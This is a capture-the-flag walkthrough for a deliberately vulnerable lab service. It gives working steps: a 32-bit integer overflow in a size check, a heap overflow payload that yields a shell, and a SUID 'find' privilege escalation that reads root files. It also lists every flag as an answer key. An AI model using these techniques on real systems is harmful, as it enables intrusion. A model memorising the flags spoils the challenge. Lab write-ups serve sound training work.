# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via
`docker build -f docker/Dockerfile .`, running it with a test
`CTF_SECRET`, and solving each flag against that live container. No
flag below was read off disk as a shortcut -- each was obtained via
the technique described, and the exact output shown here is what the
service actually returned.

## Before you start

Build and run the box:

```
docker build -t coreburnd-master -f docker/Dockerfile .
docker run -d --rm -e CTF_SECRET=<your-secret> -p 7605:7605 -p 7705:7705 coreburnd-master
```

Port 7605 is `coreburnd` (`HELP`, `WRITE <count> <size>\n<count*size
raw bytes, mod 2^32>`). Port 7705 serves the compiled binary over
plain HTTP. NX + canary + PIE are all present, but none of them are
heap mitigations, and this isn't a stack bug at all.

## Flag 1 -- recon

```
$ nc 127.0.0.1 7605
=== FENWICK SYSTEMS coreburnd (master/heapshift build) ===
Recon flag: HLC{8ad966a18d}
NX + canary + PIE on this build (none of them are stack mitigations,
and this isn't a stack bug). Challenge binary: GET /coreburnd on the file port.
Commands: HELP, WRITE <count> <size>\n<count*size raw bytes, mod 2^32>
```

## Flag 2 -- embedded build tag

```
$ curl -s -o coreburnd http://127.0.0.1:7705/coreburnd
$ strings coreburnd | grep HLC
DBG_BUILD=HLC{e6b464dfd4}
```

## Flag 3 and Flag 4 -- a 32-bit integer overflow in WRITE's own bounds check

`WRITE <count> <size>` computes `total = (unsigned)count * (unsigned)size`
as a plain 32-bit multiply, and only checks *that wrapped result*
against the connection's read-buffer cap (8192) -- never against the
actual 64-byte heap buffer (`note`) the bytes get copied into. Pick a
`count`/`size` pair whose TRUE mathematical product genuinely exceeds
2^32 but wraps (mod 2^32) to a small, in-range total, and the bounds
check passes while the real copy overflows into whatever `malloc()`
handed back right after `note` on the heap:

```python
# unlock_total = 112 + 4 = 116 -- need count*size ≡ 116 (mod 2**32), with the true product > 2**32
count, size = 100003, 772942076
# true_product = 77296526426228, which wraps to 116
```

Two heap ints sit immediately after `note` in real allocation order
(confirmed empirically against a debug build, not assumed): `checkpoint`
at `note+80`, `unlock` at `note+112`. A payload reaching offset 112
necessarily overflows through offset 80 first, so both checkpoints
fire off the same single write:

```
$ payload = b"A"*80 + struct.pack("<I", 0xBEEF) + b"A"*28 + struct.pack("<I", 0xC0DE)
$ send: WRITE 100003 772942076\n<payload>

ok
CHECKPOINT: adjacent chunk reached. Flag 3: HLC{3505a8097c}
UNLOCK confirmed (heap write hijacked control flow). Flag 4: HLC{0f9166128b}
Spawning a shell on this connection...
/bin/sh: 0: can't access tty; job control turned off
```

## Flag 5 through Flag 10 -- root

```
$ id
uid=1000(svc_coreburn) gid=1000(svc_coreburn) groups=1000(svc_coreburn)

$ cat /home/svc_coreburn/user.txt
HLC{2d639e55cd}                                                   # Flag 5

$ cat /home/svc_coreburn/notes.txt
Fenwick field-logging box, decommission list item #4e:

- coreburnd on this unit still has NX + canary + PIE. All three.
- The WRITE command's size check validates count*size, not the
  actual heap buffer. Nobody ran this past a 32-bit integer overflow
  before signing off on it.
- Ops left 'find' SUID root on this unit years ago for a log-rotation
  script that's since been retired. Never got cleaned up.

Flag 6: HLC{7e3d7a54ce}
```

Same SUID-`find` privesc every tier in this ladder has shipped with
so far:

```
$ find /root -name .suid_find_token -exec cat {} \;
Flag 7 (you found the SUID bit on /usr/bin/find -- now use it): HLC{a42cfd5dd4}

$ find /root -name escalated.txt -exec cat {} \;
Flag 8: HLC{5c3235345a}

$ find /root -name audit_notes.txt -exec cat {} \;
Fenwick Systems coreburnd audit, unit 5 of 8. Same NX+canary+PIE as
last cycle, because this bug was never a stack bug -- WRITE's size
check does the multiplication in 32 bits and never rechecks the
product against the heap buffer it ends up copied into. Someone
will fix that. Someone always says that.

Flag 9: HLC{265739632c}

$ find /root -name root.txt -exec cat {} \;
HLC{d4c3657c23}                                                   # Flag 10
```
